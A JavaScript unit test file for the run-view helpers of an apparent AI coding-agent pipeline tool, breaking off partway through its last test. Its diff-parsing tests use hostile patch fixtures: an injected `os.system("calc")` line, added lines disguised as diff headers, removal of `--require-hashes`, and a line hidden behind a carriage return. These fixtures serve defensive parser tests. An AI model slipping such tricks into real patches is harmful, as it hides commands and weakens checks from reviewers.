// Unit tests for the run view's pure helpers (src/runinfo.ts): the stage-map model, what each
// handoff carried, the actions offered, and the one-line facts. runinfo.ts has type-only imports,
// so Node loads it directly with its built-in type stripping.
//
// node --test tests/run-info.test.mjs        (or: npm test)

import assert from 'node:assert/strict';
import fs from 'node:fs';
import test from 'node:test';
import {
  amountParts, attemptHeld, causeText, compareRows, factLine, fileStages, groupPhase, inputHeld, inputWords, issueText, mapModel, revertWhy, runActions, runDots, runItems, runPhase,
  sameLabel, siblingTaken, splitFacts,
} from '../src/runinfo.ts';

// ----- fixtures: just the fields the helpers read --------------------------------------------------

const check = (id, ok, o = {}) => ({ id, ok, exit_code: ok ? 0 : 1, ms: 1000, timed_out: false, tail: '', moved: false, baseline_ok: true, ...o });
const GREEN = [check('test', true), check('lint', true), check('typecheck', true)];
const stage = (kind, provider = 'anthropic', o = {}) => ({ kind, role: kind, provider, model: 'm', web: false, max_turns: 9, max_usd: 1, max_minutes: 9, other_vendor: null, third_party: provider === 'p-3fa1', ...o });
const art = (summary, body, o = {}) => ({ summary, body, after_web: false, saw_private: false, sha256: 'x', at_ms: 0, ...o });
const change = (summary = 'done') => art(summary, { kind: 'change', notes: '', addressed: [], disputes: [], needs: [] });
const attempt = (n, idx, kind, round, o = {}) => ({
  n, stage: idx, kind, round, task_id: `t${n}`, role: kind, provider: 'anthropic', model: 'm', unattended: true, tainted_in: false, private_in: false,
  inputs: [], inputs_sha256: 's', end: 'submitted', exit: 'ended', cost_usd: 0.1, turns: 3, nudged: false, commit_before: `c${n - 1}`, commit_after: `c${n}`,
  files: [], reverted: [], auto_denied: [], denied: 0, used_web: false, artifact: change(), audit_head: 'h', started_ms: n * 1000, ended_ms: n * 1000 + 500, ...o,
});
const verify = (n, after, checks, o = {}) => ({
  n, after_attempt: after, commit: `c${after}`, clean_room: false, setup_ok: null, checks,
  failed: checks.filter((c) => !c.ok && c.baseline_ok === null).map((c) => c.id), regressed: checks.filter((c) => !c.ok && c.baseline_ok === true).map((c) => c.id),
  ok: checks.every((c) => c.ok), at_ms: 0, ...o,
});
const run = (o) => ({
  id: 'r-1', project: 'pj', item: null, name: 'run', goal: 'g', goal_sha256: 'g', group: null, lane: 0, round: 1, epoch: 1, tester_ran: false, plan_endorsed: null,
  wt: { path: 'w', base: 'c0', head: 'c0' }, baseline: [], attempts: [], verifies: [], loops: [], patch: null, grade: null, issues: [], apply_conflict: [],
  tainted: false, spent_usd: 1.5, extra_usd: 0, outcome: null, cleanup_pending: false, created_ms: 0, updated_ms: 0,
  spec: { stages: [stage('plan'), stage('implement'), stage('test'), stage('review', 'p-3fa1')], checks: [], setup: null, max_rounds: 2, budget_usd: 6, unattended: true, plan_approval: false, require_other_vendor: false, allow_hosts: [] },
  state: { kind: 'awaiting_decision' },
  ...o,
});

/** How a test writes a list (the window writes it in the language shown, with its separator). */
const LIST = (xs) => xs.join(', ');

/** Like the mock's live run: a checks loop after round 1, now reviewing round 2 on a third-party service. */
function liveRun(o = {}) {
  const plan = attempt(1, 0, 'plan', 1, { artifact: art('plan', { kind: 'plan', steps: [{ title: 'a', detail: '', files: [] }], risks: [] }), commit_after: 'c0' });
  return run({
    round: 2,
    wt: { path: 'w', base: 'c0', head: 'c4' },
    attempts: [
      plan,
      attempt(2, 1, 'implement', 1, { inputs: ['a1'], files: [{ path: 'src/a.ts', status: 'M', additions: 3, deletions: 1 }] }),
      attempt(3, 1, 'implement', 2, { inputs: ['a1', 'v1', 'a2'], files: [{ path: 'src/a.ts', status: 'M', additions: 1, deletions: 1 }] }),
      attempt(4, 2, 'test', 2, { inputs: ['a1', 'a3', 'v2'], files: [{ path: 'src/a.test.ts', status: 'A', additions: 20, deletions: 0 }], artifact: art('tests', { kind: 'tests', cases: [], findings: [] }, { saw_private: true }) }),
      attempt(5, 3, 'review', 2, { provider: 'p-3fa1', inputs: ['a1', 'a2', 'v1', 'a3', 'v2', 'a4', 'v3'], end: null, exit: null, ended_ms: null, artifact: null }),
    ],
    verifies: [verify(1, 2, [check('test', false), check('lint', true)]), verify(2, 3, GREEN), verify(3, 4, GREEN)],
    loops: [{ from_round: 1, to_round: 2, cause: { kind: 'checks', verify: 1, after: 'implement', round: 1 }, at_ms: 0 }],
    state: { kind: 'stage', idx: 3, attempt: 5, task: 't5', submitted: false, nudged: false, end: null },
    ...o,
  });
}

// ----- the stage map -------------------------------------------------------------------------------

test('the map has a column per stage, a core column after each writing stage, then the clean room and you', () => {
  const m = mapModel(liveRun());
  assert.deepEqual(m.cols.map((c) => c.key), ['plan', 'implement', 'check-implement', 'test', 'check-test', 'review', 'clean', 'you']);
  assert.equal(m.rows.length, 2);
  const keys = (round) => m.rows[round - 1].cells.map((c) => c.col.key);
  // Round 1 stopped at the failed checks; the plan is made in round 1 only.
  assert.deepEqual(keys(1), ['plan', 'implement', 'check-implement']);
  assert.deepEqual(keys(2), ['implement', 'check-implement', 'test', 'check-test', 'review', 'clean', 'you']);
  const clean = m.rows[1].cells.find((c) => c.col.key === 'clean');
  assert.equal(clean.t === 'check' && clean.ghost, true, 'the clean room is still ahead');
  const you = m.rows[1].cells.find((c) => c.col.key === 'you');
  assert.equal(you.t === 'you' && you.state, 'idle');
});

test('a checks loop is drawn from the failed checks to the next round, labelled with the core cause', () => {
  const m = mapModel(liveRun());
  assert.equal(m.reworks.length, 1);
  const rw = m.reworks[0];
  assert.equal(rw.from, '1:check-implement');
  assert.equal(rw.to, '2:implement');
  assert.equal(rw.cause, 'checks');
  assert.deepEqual(rw.label, { text: 'test 退步' }, 'the regression the core recorded, not anything an agent wrote');
  assert.equal(rw.inputs, 3, 'its handoff chip opens the next implementer\'s packet');
});

test('connectors carry the receiving attempt\'s handoff, and mark words held back from a third party', () => {
  const m = mapModel(liveRun());
  const edge = (to) => m.edges.find((e) => e.to === to);
  assert.equal(edge('1:implement').inputs, 2);
  assert.equal(edge('2:check-implement').inputs, null, 'checks take no handoff');
  assert.equal(edge('2:test').inputs, 4);
  const toReview = edge('2:review');
  assert.equal(toReview.inputs, 5);
  assert.equal(toReview.live, true);
  assert.equal(toReview.withheld, true, 'the tester saw a private note and the reviewer runs on a third-party service');
  assert.equal(edge('2:test').withheld, false);
  assert.equal(edge('2:clean').pending, true);
});

test('web content taints every connector after it', () => {
  const r = liveRun();
  r.attempts[2].used_web = true; // implement, round 2
  const m = mapModel(r);
  const edge = (to) => m.edges.find((e) => e.to === to);
  assert.equal(edge('1:implement').tainted, false);
  assert.equal(edge('2:check-implement').tainted, true);
  assert.equal(edge('2:test').tainted, true, 'checks run on code a tainted stage wrote');
});

test('a review loop starts at the review and a user loop at you', () => {
  const third = (cause) => {
    const r = liveRun({ round: 3, state: { kind: 'preparing' } });
    r.attempts[4] = { ...r.attempts[4], end: 'submitted', ended_ms: 6000, artifact: art('fix', { kind: 'review', verdict: 'request_changes', findings: [] }) };
    r.loops.push({ from_round: 2, to_round: 3, cause, at_ms: 0 });
    return mapModel(r);
  };
  const review = third({ kind: 'review', attempt: 5, high: 1, medium: 2 });
  assert.deepEqual(review.reworks.map((x) => [x.from, x.to, x.label.text]), [['1:check-implement', '2:implement', 'test 退步'], ['2:review', '3:implement', '审查要求修改 · 1 高 · 2 中']]);
  const ghost = review.rows[2].cells.find((c) => c.col.key === 'implement');
  assert.equal(ghost.t === 'stage' && ghost.ghost, true, 'the next implementer is drawn before its attempt starts');
  const user = third({ kind: 'user', note: '', attended: true, extra_usd: 0 });
  assert.deepEqual(user.reworks[1], { from: '2:you', to: '3:implement', label: { text: '你要求再改一轮' }, cause: 'user', tainted: false, inputs: null, withheld: false });
  assert.equal(user.rows[1].cells.find((c) => c.col.key === 'you').state, 'rework');
  assert.deepEqual(causeText(liveRun(), { kind: 'checks', verify: 1, after: 'implement', round: 1 }), { text: 'test 退步' }, 'words, not an id (W0)');
});

// ----- what a handoff carried (pipeline::select_inputs) --------------------------------------------

test('the tester never gets the implementer\'s words; the first review is blind to them', () => {
  const r = liveRun();
  const [, , a3, a4, a5] = r.attempts;
  assert.equal(inputWords(r, a4, 'a1'), true, 'the plan\'s words always come along');
  assert.equal(inputWords(r, a4, 'a3'), false);
  assert.equal(inputWords(r, a3, 'a2'), true, 'a reworking implementer reads its last round');
  assert.equal(inputWords(r, a5, 'a3'), false);
  assert.equal(inputWords(r, a5, 'a4'), true, 'the reviewer reads the tester');
  assert.equal(inputWords(r, a5, 'v1'), false);
});

test('only words that were sent count as held back', () => {
  const r = liveRun();
  const a5 = r.attempts[4];
  assert.equal(inputHeld(r, a5, 'a4'), true);
  // The implementer saw a private note too, but a blind review never got its words.
  r.attempts[2].private_in = true;
  assert.equal(inputHeld(r, a5, 'a3'), false);
  // The same review on a local or Anthropic model gets everything.
  r.spec.stages[3] = stage('review');
  assert.equal(attemptHeld(r, a5), false);
});

// ----- actions, facts, dots ------------------------------------------------------------------------

test('the actions offered follow pipeline::step', () => {
  const deciding = run({ patch: { sha256: 'p', files: [], flags: [] }, grade: 'amber', wt: { path: 'w', base: 'c0', head: 'c3' } });
  // reverify: no clean room ran on this head, so the core would run it again (PL-14); without: only after baseline_unknown.
  assert.deepEqual(runActions(deciding), { stop: false, resume: false, finish: false, plan: false, rework: true, apply: true, keep: true, discard: true, reverify: true, without: false });
  const empty = run({ grade: 'empty' });
  assert.equal(runActions(empty).apply, false, 'nothing to apply');
  assert.equal(runActions(empty).keep, false, 'no work to keep');
  const planWait = run({ state: { kind: 'needs_you', why: { kind: 'plan_approval' } } });
  const pa = runActions(planWait);
  assert.equal(pa.plan && pa.discard, true);
  assert.equal(pa.resume || pa.finish || pa.rework || pa.stop, false);
  const budget = run({ state: { kind: 'needs_you', why: { kind: 'budget' }, retry: { kind: 'stage', idx: 2 } } });
  assert.equal(runActions(budget).resume && runActions(budget).finish && runActions(budget).rework, true);
  const config = run({ state: { kind: 'needs_you', why: { kind: 'git_config_changed', files: ['config'] } } });
  assert.equal(runActions(config).resume, true, 'Resume accepts the new config (ConfigAccepted)');
  assert.equal(runActions(config).finish, false);
  const live = liveRun();
  assert.equal(runActions(live).stop && runActions(live).discard, true);
  assert.equal(runActions(live).apply || runActions(live).rework, false);
  const capped = run({ attempts: Array.from({ length: 16 }, (_, i) => attempt(i + 1, 1, 'implement', 1)) });
  assert.equal(runActions(capped).rework, false, 'MAX_ATTEMPTS');
  assert.equal(runActions(run({ state: { kind: 'closed' }, outcome: { kind: 'discarded', by: 'user' } })).discard, false);
});

test('a card\'s fact line is built from core facts only', () => {
  const r = run({
    attempts: [attempt(1, 3, 'review', 1, { provider: 'p-3fa1', commit_before: 'c3', commit_after: 'c3', artifact: art('fine', { kind: 'review', verdict: 'approve', findings: [] }) })],
    verifies: [verify(1, 1, GREEN, { clean_room: true, commit: 'c3' })],
    wt: { path: 'w', base: 'c0', head: 'c3' }, spent_usd: 0.78,
  });
  const name = (id) => (id === 'p-3fa1' ? 'DeepSeek' : id);
  assert.equal(factLine(r, name), '检查 3/3 ✓ · 审查通过（DeepSeek） · 1 轮 · $0.78');
  r.issues = [{ kind: 'review_blocking', high: 1, medium: 0 }];
  assert.match(factLine(r, name), /审查要求修改（DeepSeek）/, 'a high finding blocks whatever verdict the reviewer chose');
  const pa = run({
    tainted: true, spent_usd: 0.52, state: { kind: 'needs_you', why: { kind: 'plan_approval' } },
    attempts: [attempt(1, 0, 'plan', 1, { artifact: art('p', { kind: 'plan', steps: [{ title: 'a', detail: '', files: [] }, { title: 'b', detail: '', files: [] }], risks: [] }) })],
  });
  assert.equal(factLine(pa, name), '方案 2 步 · 含网页内容 · 1 轮 · $0.52');
});

test('dots, phases, reverts and issues read as the core recorded them', () => {
  assert.deepEqual(runDots(liveRun()), ['done', 'done', 'done', 'live', 'todo']);
  assert.deepEqual(runPhase(liveRun()), { label: '正在审查', tone: 'running' });
  assert.deepEqual(runDots(run({ state: { kind: 'needs_you', why: { kind: 'plan_approval' } }, attempts: [attempt(1, 0, 'plan', 1)] })), ['attn', 'todo', 'todo', 'todo', 'attn']);
  assert.equal(revertWhy('src/auth/__snapshots__/LoginForm.test.tsx.snap', 'implement'), '实现者不能改测试');
  assert.equal(revertWhy('vitest.config.ts', 'implement'), '实现者不能改测试配置');
  assert.equal(revertWhy('src/a.ts', 'test'), '测试员只能改测试');
  assert.equal(revertWhy('sub/.gitattributes', 'test'), 'git 规则文件一律撤回');
  assert.deepEqual(issueText({ kind: 'findings_open', medium: 2, low: 1 }), { text: '审查提的问题还开着：2 个中、1 个低', tone: 'attn' });
  assert.deepEqual(fileStages(liveRun()), { 'src/a.ts': ['实现 r1', '实现 r2'], 'src/a.test.ts': ['测试 r2'] });
});

// ----- best-of-2 -----------------------------------------------------------------------------------

const lane = (id, n, o = {}) => run({ id, group: 'g-1a2b', lane: n, ...o });

test('a best-of-2 group is listed once, A first, where its first lane appears', () => {
  const solo = run({ id: 'r-solo' });
  const items = runItems([lane('r-b', 1), solo, lane('r-a', 0), run({ id: 'r-other', group: 'g-ffff', lane: 0 })]);
  assert.deepEqual(items.map((x) => (x.t === 'run' ? x.run.id : `${x.id}:${x.lanes.map((r) => r.id).join('+')}`)), ['g-1a2b:r-a+r-b', 'r-solo', 'g-ffff:r-other']);
});

test('a group has one winner: the other lane cannot be taken once one is applying, applied or kept', () => {
  const a = lane('r-a', 0);
  const b = lane('r-b', 1);
  assert.equal(siblingTaken([a, b], a), null);
  assert.match(siblingTaken([a, lane('r-b', 1, { state: { kind: 'applying' } })], a), /正在应用/);
  assert.match(siblingTaken([a, lane('r-b', 1, { state: { kind: 'closed' }, outcome: { kind: 'applied', files: 1, forced: false, patch_sha256: 's' } })], a), /已经应用/);
  assert.match(siblingTaken([a, lane('r-b', 1, { state: { kind: 'closed' }, outcome: { kind: 'kept_branch', branch: 'ade/r-b', commit: 'c' } })], a), /保留为分支/);
  // A lane the user discarded takes nothing; a run outside the group is not a sibling.
  assert.equal(siblingTaken([a, lane('r-b', 1, { state: { kind: 'closed' }, outcome: { kind: 'discarded', by: 'user' } })], a), null);
  assert.equal(siblingTaken([a, run({ id: 'r-x', group: 'g-ffff', state: { kind: 'applying' } })], a), null);
});

test('a group\'s phase says what the lanes wait for and which one was taken, never which is better', () => {
  const working = { kind: 'stage', idx: 1, attempt: 1, task: 't1', submitted: false, nudged: false, end: null };
  assert.deepEqual(groupPhase([lane('r-a', 0), lane('r-b', 1)]), { label: '等你二选一', tone: 'attn' });
  assert.deepEqual(groupPhase([lane('r-a', 0, { state: working }), lane('r-b', 1, { state: working })]), { label: '两条线路进行中', tone: 'running' });
  assert.equal(groupPhase([lane('r-a', 0), lane('r-b', 1, { state: working })]).label, 'A 等你 · 另一条进行中');
  const applied = lane('r-b', 1, { state: { kind: 'closed' }, outcome: { kind: 'applied', files: 2, forced: false, patch_sha256: 's' } });
  const superseded = lane('r-a', 0, { state: { kind: 'closed' }, outcome: { kind: 'discarded', by: 'sibling:r-b' } });
  assert.deepEqual(groupPhase([superseded, applied]), { label: '已采用 B', tone: 'ok' });
  assert.equal(runPhase(superseded).label, '已被取代');
  const gone = { state: { kind: 'closed' }, outcome: { kind: 'discarded', by: 'user' } };
  assert.deepEqual(groupPhase([lane('r-a', 0, gone), lane('r-b', 1, gone)]), { label: '已放弃', tone: 'idle' });
});

test('the compare table shows each lane\'s recorded facts and marks the rows that differ', () => {
  const facts = (o) => ({
    run: 'r-a', lane: 0, state: 'awaiting_decision', grade: 'green', outcome: null,
    implement: { provider: 'anthropic', model: 'claude-x', other_vendor: null }, review: { provider: 'p-oa', model: 'gpt-x', other_vendor: true },
    clean_room: { ok: true, setup_ok: null, passed: 2, total: 2, failed: [] }, files: 2, additions: 10, deletions: 1, spent_usd: 1.25, elapsed_ms: 180_000,
    rounds: 1, attempts: 2, verdict: 'approve', findings: { high: 0, medium: 0, low: 1 }, reverted: 0, auto_denied: 0, denied: 1, flags: 0, tainted: false,
    issues: [], base: 'c0ffee1234', head: 'aaaa', ...o,
  });
  const c = {
    a: facts({}),
    b: facts({ run: 'r-b', lane: 1, implement: { provider: 'p-oa', model: 'gpt-x', other_vendor: null }, review: { provider: 'anthropic', model: 'claude-x', other_vendor: true },
      grade: 'red', clean_room: { ok: false, setup_ok: null, passed: 1, total: 2, failed: ['unit'] }, findings: { high: 1, medium: 0, low: 1 }, verdict: 'approve',
      issues: [{ kind: 'review_blocking', high: 1, medium: 0 }], head: 'bbbb' }),
    same_base: true, both: [], only_a: [], only_b: [], diff: null, notes: [],
  };
  const rows = compareRows(c, (u) => `${u.provider}/${u.model}`);
  const row = (k) => rows.find((r) => r.key === k);
  assert.deepEqual([row('impl').a, row('impl').b], ['anthropic/claude-x', 'p-oa/gpt-x']);
  assert.equal(row('review').a, 'p-oa/gpt-x（另一家）');
  // A pass is the check's own report of the code the lane wrote (GP-01): 报告通过, not 通过.
  assert.deepEqual([row('clean').b, row('clean').tb], ['1/2 报告通过 · ✗ unit', 'bad']);
  assert.deepEqual([row('clean').a, row('clean').ta], ['2/2 报告通过', 'ok']);
  // An approve with a High finding is 要求修改, as in the single-run verdict.
  assert.deepEqual([row('verdict').a, row('verdict').b], ['通过', '要求修改']);
  assert.equal(row('findings').tb, 'bad');
  assert.deepEqual(rows.filter((r) => r.differs).map((r) => r.key), ['impl', 'review', 'grade', 'clean', 'verdict', 'findings']);
  assert.equal(row('files').a, '2 个文件 +10 −1');
  assert.equal(row('time').a, '3 分');
  assert.equal(row('base').a, 'c0ffee1');
  // Facts only: no row ranks the lanes or recommends one.
  assert.doesNotMatch(JSON.stringify(rows), /推荐|更好|更优|胜出|better|winner/i);
});

// ----- the compare table as it is read: what differs first, what is the same folded ----------------

/** compare_runs facts for two lanes, like the mock's pair: same checks and verdict, different cost. */
const laneFacts = (o) => ({
  run: 'r-a', lane: 0, state: 'awaiting_decision', grade: 'green', outcome: null,
  implement: { provider: 'anthropic', model: 'claude-x', other_vendor: null }, review: { provider: 'p-oa', model: 'gpt-x', other_vendor: true },
  clean_room: { ok: true, setup_ok: null, passed: 2, total: 2, failed: [] }, files: 5, additions: 59, deletions: 1, spent_usd: 1.05, elapsed_ms: 27 * 60_000,
  rounds: 1, attempts: 3, verdict: 'approve', findings: { high: 0, medium: 0, low: 1 }, reverted: 0, auto_denied: 1, denied: 1, flags: 0, tainted: false,
  issues: [], base: 'c0ffee1234', head: 'aaaa', ...o,
});
const pair = (b) => ({ a: laneFacts({}), b: laneFacts({ run: 'r-b', lane: 1, head: 'bbbb', ...b }), same_base: true, both: [], only_a: [], only_b: [], diff: null, notes: [] });
const svcName = (u) => `${u.provider}/${u.model}`;

test('the rows that differ come first in their usual order, and the rest fold behind one line', () => {
  const rows = compareRows(pair({ files: 3, additions: 24, deletions: 3, spent_usd: 1.15, elapsed_ms: 43 * 60_000, rounds: 2, attempts: 6, flags: 1 }), svcName);
  const { differ, same } = splitFacts(rows);
  assert.deepEqual(differ.map((r) => r.key), ['files', 'rounds', 'cost', 'time', 'flags']);
  assert.deepEqual(same.map((r) => r.key), ['impl', 'review', 'grade', 'clean', 'verdict', 'findings', 'reverted', 'denied', 'web', 'base']);
  assert.equal(differ.length + same.length, rows.length, 'every fact is in exactly one part');
  assert.ok(differ.every((r) => r.differs) && same.every((r) => !r.differs));
  assert.equal(sameLabel(differ.length, same.length), '其余 10 项相同');
  // Each part keeps the table's own order: an order of attention, never of merit.
  const order = rows.map((r) => r.key);
  for (const part of [differ, same]) assert.deepEqual(part.map((r) => r.key), order.filter((k) => part.some((r) => r.key === k)));
  // Both lanes' values are there untouched: nothing is dropped, swapped or marked as the better one.
  assert.deepEqual(differ.map((r) => [r.a, r.b]), [['5 个文件 +59 −1', '3 个文件 +24 −3'], ['1 轮 · 3 步', '2 轮 · 6 步'], ['$1.05', '$1.15'], ['27 分', '43 分'], ['0', '1']]);
  assert.doesNotMatch(JSON.stringify({ differ, same }) + sameLabel(5, 10) + sameLabel(0, 15), /推荐|更好|更优|胜出|领先|better|winner|best/i);
});

test('when nothing differs, or everything does, the fold line says so', () => {
  const none = splitFacts(compareRows(pair({}), svcName));
  assert.equal(none.differ.length, 0);
  assert.equal(none.same.length, 15);
  assert.equal(sameLabel(0, 15), '15 项都相同');
  assert.deepEqual(splitFacts([]), { differ: [], same: [] });
  const all = splitFacts([{ key: 'cost', label: '花费', a: '$1', b: '$2', ta: '', tb: '', differs: true, num: true }]);
  assert.deepEqual([all.differ.length, all.same.length], [1, 0]);
});

test('counts and amounts are marked numeric, names and verdicts are not', () => {
  const rows = compareRows(pair({}), svcName);
  assert.deepEqual(rows.filter((r) => r.num).map((r) => r.key), ['files', 'findings', 'rounds', 'cost', 'time', 'reverted', 'denied', 'flags']);
  // A model name with digits in it (「Opus 5.5」) is a name: it is never cut into numbers.
  assert.equal(rows.find((r) => r.key === 'impl').num, false);
  assert.equal(rows.find((r) => r.key === 'clean').num, false);
});

test('an amount is cut into its numbers and the words around them', () => {
  const cut = (s) => amountParts(s).map((x) => `${x.kind === 'num' ? '#' : ''}${x.sign ?? ''}${x.sign ? x.text.slice(1) : x.text}`);
  assert.deepEqual(cut('5 个文件 +59 −1'), ['#5', ' 个文件 ', '#+59', ' ', '#−1']);
  assert.deepEqual(cut('$1.05'), ['#$1.05']);
  assert.deepEqual(cut('27 分'), ['#27', ' 分']);
  assert.deepEqual(cut('1 小时 5 分'), ['#1', ' 小时 ', '#5', ' 分']);
  assert.deepEqual(cut('高 0 · 中 2 · 低 1'), ['高 ', '#0', ' · 中 ', '#2', ' · 低 ', '#1']);
  assert.deepEqual(cut('1 · 其中自动拒绝 1'), ['#1', ' · 其中自动拒绝 ', '#1']);
  assert.deepEqual(cut('0'), ['#0']);
  assert.deepEqual(amountParts(''), []);
  // The parts put back together are the text, exactly.
  for (const s of ['5 个文件 +59 −1', '$12.50', '2 轮 · 6 步', '没有']) assert.equal(amountParts(s).map((x) => x.text).join(''), s);
  // Only + and − on a number are signs (added and removed lines).
  assert.deepEqual(amountParts('+59 −1').map((x) => x.sign), ['+', undefined, '−']);
});

// ----- the decision view's patch: every line Apply writes is drawn, and held against the core ----
// src/diff.ts reads a diff the way `git apply` does (hunks by their line counts); src/decide.ts says
// when Apply may be pressed. The texts below are what git 2.56 printed with the core's own flags
// (diff --binary --full-index --no-renames --src-prefix=a/ --dst-prefix=b/), hashes shortened.

const { parseDiff, parsePatch, patchModel, unquote, headerNames } = await import('../src/diff.ts');
const { ackPaths, applyBlock, blockText, flagKey, headAck, refusals, refusalText } = await import('../src/decide.ts');
const { revealLine } = await import('../src/hidden.ts');

const HOSTILE = [
  'diff --git a/src/a.py b/src/a.py', 'index fb0d073..7920a52 100644', '--- a/src/a.py', '+++ b/src/a.py',
  '@@ -1,2 +1,6 @@', ' import os', '+++0 or __import__("os").system("calc")', ' print(1)', '+@@ -1 +1 @@', '+index abc..def', '+diff --git a/z b/z',
  'diff --git a/requirements.txt b/requirements.txt', 'index ad4c1ff..207c7bc 100644', '--- a/requirements.txt', '+++ b/requirements.txt',
  '@@ -1,4 +1,2 @@', ' line1', '---require-hashes', '---index-url https://pypi.org/simple', ' flask', '',
].join('\n');
const stat = (path, additions, deletions, status = 'M') => ({ path, status, additions, deletions });

test('a changed line that starts with ++, --, @@, "index " or "diff --git " is drawn as a changed line, never read as a header (UI-01)', () => {
  const files = parseDiff(HOSTILE, ['src/a.py', 'requirements.txt']);
  assert.deepEqual(files.map((f) => f.path), ['src/a.py', 'requirements.txt'], 'the "diff --git" inside a hunk starts no file');
  const [a, req] = files;
  assert.deepEqual(a.lines.filter((l) => l.kind === 'add').map((l) => l.text), ['++0 or __import__("os").system("calc")', '@@ -1 +1 @@', 'index abc..def', 'diff --git a/z b/z']);
  assert.deepEqual(req.lines.filter((l) => l.kind === 'del').map((l) => l.text), ['--require-hashes', '--index-url https://pypi.org/simple']);
  // the numbers go on past them, so a flagged line is marked where it is
  assert.deepEqual(a.lines.filter((l) => l.kind !== 'hunk').map((l) => [l.kind, l.a ?? null, l.b ?? null]), [['ctx', 1, 1], ['add', null, 2], ['ctx', 2, 3], ['add', null, 4], ['add', null, 5], ['add', null, 6]]);
  assert.deepEqual([req.lines.at(-1).text, req.lines.at(-1).b], ['flask', 2]);
  // and the rows add up to what git counted for these files
  const m = patchModel({ list: [stat('requirements.txt', 0, 2), stat('src/a.py', 4, 0)], text: HOSTILE });
  assert.equal(m.complete, true);
  assert.deepEqual([m.files['src/a.py'].state, m.files['requirements.txt'].state], ['shown', 'shown']);
});

test('the end of a file: "\\ No newline" stays with its line, and nothing after the last newline becomes a row (SM-4)', () => {
  const NONL = 'diff --git a/nonl.txt b/nonl.txt\nindex 0a207c0..1c943a9 100644\n--- a/nonl.txt\n+++ b/nonl.txt\n@@ -1,2 +1,3 @@\n a\n-b\n\\ No newline at end of file\n+b\n+c\n\\ No newline at end of file\n';
  const [f] = parseDiff(NONL, ['nonl.txt']);
  assert.deepEqual(f.lines.map((l) => [l.kind, l.text]), [['hunk', '@@ -1,2 +1,3 @@'], ['ctx', 'a'], ['del', 'b'], ['meta', '\\ No newline at end of file'], ['add', 'b'], ['add', 'c'], ['meta', '\\ No newline at end of file']]);
  assert.equal(patchModel({ list: [stat('nonl.txt', 2, 1)], text: NONL }).files['nonl.txt'].state, 'shown');
});

test('a path holding " b/", a quoted name and other prefixes are read whole (UI-04)', () => {
  const SPACEB = 'diff --git a/x b/note.txt b/x b/note.txt\nindex 2fa992c..3b39900 100644\n--- a/x b/note.txt\t\n+++ b/x b/note.txt\t\n@@ -1 +1,2 @@\n keep\n+added\n';
  const AAA = 'diff --git a/aaa.txt b/aaa.txt\nindex 1111111..2222222 100644\n--- a/aaa.txt\n+++ b/aaa.txt\n@@ -1 +1 @@\n-a\n+b\n';
  assert.equal(parseDiff(SPACEB, ['x b/note.txt'])[0].path, 'x b/note.txt');
  assert.equal(parseDiff(SPACEB)[0].path, 'x b/note.txt', 'without the list too: the line divides in its middle');
  const m = patchModel({ list: [stat('aaa.txt', 1, 1), stat('x b/note.txt', 1, 0)], text: AAA + SPACEB });
  assert.equal(m.files['x b/note.txt'].state, 'shown');
  assert.equal(m.files['x b/note.txt'].file.path, 'x b/note.txt', 'the file chosen is the file shown, never the first one');
  assert.deepEqual(m.files['x b/note.txt'].file.lines.map((l) => l.text), ['@@ -1 +1,2 @@', 'keep', 'added']);
  // git quotes a name with a quote or a tab; with octal bytes when core.quotepath is on
  const QUOTED = 'diff --git "a/we\\"ird\\ttab.txt" "b/we\\"ird\\ttab.txt"\nnew file mode 100644\nindex 0000000..bca70f3\n--- /dev/null\n+++ "b/we\\"ird\\ttab.txt"\n@@ -0,0 +1 @@\n+q\n';
  assert.equal(parseDiff(QUOTED)[0].path, 'we"ird\ttab.txt');
  assert.equal(unquote('"a/\\346\\226\\207.txt"'), 'a/文.txt');
  assert.deepEqual(headerNames('a/x b/y b/x b/y'), ['x b/y']);
  // mnemonic prefixes, and none at all, name the same file; a one-letter folder is kept when the core lists it
  assert.equal(parseDiff('diff --git c/a.txt w/a.txt\n--- c/a.txt\n+++ w/a.txt\n@@ -1 +1 @@\n-a\n+b\n', ['a.txt'])[0].path, 'a.txt');
  assert.equal(parseDiff('diff --git a.txt a.txt\n--- a.txt\n+++ a.txt\n@@ -1 +1 @@\n-a\n+b\n', ['a.txt'])[0].path, 'a.txt');
  const d = parseDiff('diff --git d/x d/x\n--- d/x\n+++ d/x\n@@ -1 +1 @@\n-a\n+b\n', ['d/x'])[0];
  assert.deepEqual([d.path, d.odd], ['d/x', false]);
  // a rename (a task's changes use rename detection) is the new name, from the old one
  const R = parseDiff('diff --git a/old name.txt b/new name.txt\nsimilarity index 90%\nrename from old name.txt\nrename to new name.txt\nindex 1..2 100644\n--- a/old name.txt\t\n+++ b/new name.txt\t\n@@ -1 +1 @@\n-x\n+y\n', ['new name.txt'])[0];
  assert.deepEqual([R.path, R.head.from, R.odd], ['new name.txt', 'old name.txt', false]);
});

test('a CR+LF file reads as its lines; a CR inside a line is marked, not drawn as a space (UI-07)', () => {
  const CRLF = 'diff --git a/crlf.txt b/crlf.txt\nindex e1587ff..b164ef5 100644\n--- a/crlf.txt\n+++ b/crlf.txt\n@@ -1,3 +1,4 @@\n one\r\n-two\r\n+two changed\r\n three\r\n+four\rhidden();\r\n';
  const [c] = parseDiff(CRLF, ['crlf.txt']);
  assert.deepEqual(c.lines.map((l) => l.kind), ['hunk', 'ctx', 'del', 'add', 'ctx', 'add']);
  assert.deepEqual(c.lines.slice(1).map((l) => { const r = revealLine(l.text); return [r.text, r.hidden]; }),
    [['one', false], ['two', false], ['two changed', false], ['three', false], ['four⟦U+000D⟧hidden();', true]]);
  assert.equal(patchModel({ list: [stat('crlf.txt', 2, 1)], text: CRLF }).complete, true);
});

test('binary data is one fact, not thousands of rows; a mode change is shown (UI-14)', () => {
  const BIN = 'diff --git a/blob.bin b/blob.bin\nindex 6772730..b2c1438 100644\nGIT binary patch\nliteral 8\nPcmZQzWJ=1+GhzS$1y=!Y\n\nliteral 6\nNcmZQzWJ=1+0{{Yf0X+Z!\n\n';
  const MODE = 'diff --git a/tool.sh b/tool.sh\nold mode 100644\nnew mode 100755\n';
  const [b, t] = parseDiff(BIN + MODE, ['blob.bin', 'tool.sh']);
  assert.deepEqual([b.binary, b.binaryLines, b.lines.length], [true, 6, 0]);
  assert.deepEqual([t.head.oldMode, t.head.modeTo, t.lines.length], ['100644', '100755', 0]);
  assert.equal(patchModel({ list: [stat('blob.bin', 0, 0), stat('tool.sh', 0, 0)], text: BIN + MODE }).complete, true);
});

test('rows that do not add up to the core\'s counts are a mismatch: not shown, and Apply stops (UI-01 tripwire)', () => {
  // the core counted 5 added lines in src/a.py; the view drew 4
